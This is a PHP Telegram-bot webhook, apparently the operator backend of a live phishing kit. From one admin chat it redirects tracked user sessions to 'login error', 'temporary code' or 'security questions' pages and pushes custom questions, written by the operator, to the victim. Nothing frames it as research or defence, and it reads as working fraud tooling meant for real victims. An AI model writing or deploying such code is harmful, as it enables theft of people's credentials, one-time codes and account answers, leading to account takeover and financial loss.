<?php
require 'config.php';

$update = json_decode(file_get_contents('php://input'), true);
if (!$update) exit;

$sesiones = cargarSesiones();

if (isset($update['callback_query'])) {
    $cb = $update['callback_query'];
    $chatId = (string)($cb['message']['chat']['id'] ?? '');
    $data = (string)($cb['data'] ?? '');

    if ($chatId !== (string)ADMIN_CHAT_ID) exit;

    if (strpos($data, 'ir|') === 0) {
        [, $destino, $sid] = explode('|', $data, 3);
        $sid = limpiarId($sid);
        if (!isset($sesiones[$sid])) $sesiones[$sid] = [];

        $esError = in_array($destino, ['login_error', 'temporal_error', 'preguntas_error'], true);
        $sesiones[$sid]['destino'] = $destino;
        $sesiones[$sid]['error'] = $esError;
        $sesiones[$sid]['estado'] = $esError ? 'error' : 'redirigido';
        $sesiones[$sid]['actualizado'] = date('Y-m-d H:i:s');
        guardarSesiones($sesiones);

        enviarTelegram('answerCallbackQuery', [
            'callback_query_id' => $cb['id'],
            'text' => "Destino: {$destino}"
        ]);

        enviarTarjetaControl($sid, $sesiones, "🔄 Acción: {$destino}");
        exit;
    }

    if (strpos($data, 'preg|') === 0) {
        [, $sid] = explode('|', $data, 2);
        $sid = limpiarId($sid);
        if (!isset($sesiones[$sid])) $sesiones[$sid] = [];

        $sesiones['admin_flujo'] = [
            'paso' => 'p1',
            'sid'  => $sid
        ];
        guardarSesiones($sesiones);

        enviarTelegram('answerCallbackQuery', [
            'callback_query_id' => $cb['id'],
            'text' => 'Escribe la Pregunta 1'
        ]);

        enviarTelegram('sendMessage', [
            'chat_id' => ADMIN_CHAT_ID,
            'text' => "✍️ *Escribe la primera pregunta personalizada:*\nID: `{$sid}`",
            'parse_mode' => 'Markdown'
        ]);
        exit;
    }
}

if (isset($update['message']['text'])) {
    $msg = $update['message'];
    $chatId = (string)($msg['chat']['id'] ?? '');
    $texto = trim($msg['text']);

    if ($chatId !== (string)ADMIN_CHAT_ID) exit;

    $flujo = $sesiones['admin_flujo'] ?? null;
    if (!$flujo) exit;

    $sid = limpiarId($flujo['sid']);

    if ($flujo['paso'] === 'p1') {
        $sesiones[$sid]['p1'] = $texto;
        $sesiones['admin_flujo']['paso'] = 'p2';
        guardarSesiones($sesiones);

        enviarTelegram('sendMessage', [
            'chat_id' => ADMIN_CHAT_ID,
            'text' => "✍️ *Ahora escribe la segunda pregunta personalizada:*",
            'parse_mode' => 'Markdown',
            'reply_to_message_id' => $msg['message_id']
        ]);
        exit;
    }

    if ($flujo['paso'] === 'p2') {
        $sesiones[$sid]['p2'] = $texto;
        $sesiones[$sid]['destino'] = 'preguntas';
        $sesiones[$sid]['error'] = false;
        $sesiones[$sid]['estado'] = 'preguntas_listas';
        unset($sesiones['admin_flujo']);
        guardarSesiones($sesiones);

        enviarTelegram('sendMessage', [
            'chat_id' => ADMIN_CHAT_ID,
            'text' => "✅ *Preguntas guardadas y usuario redirigido.*",
            'parse_mode' => 'Markdown',
            'reply_to_message_id' => $msg['message_id']
        ]);

        enviarTarjetaControl($sid, $sesiones, '📝 Preguntas Enviadas');
        exit;
    }
}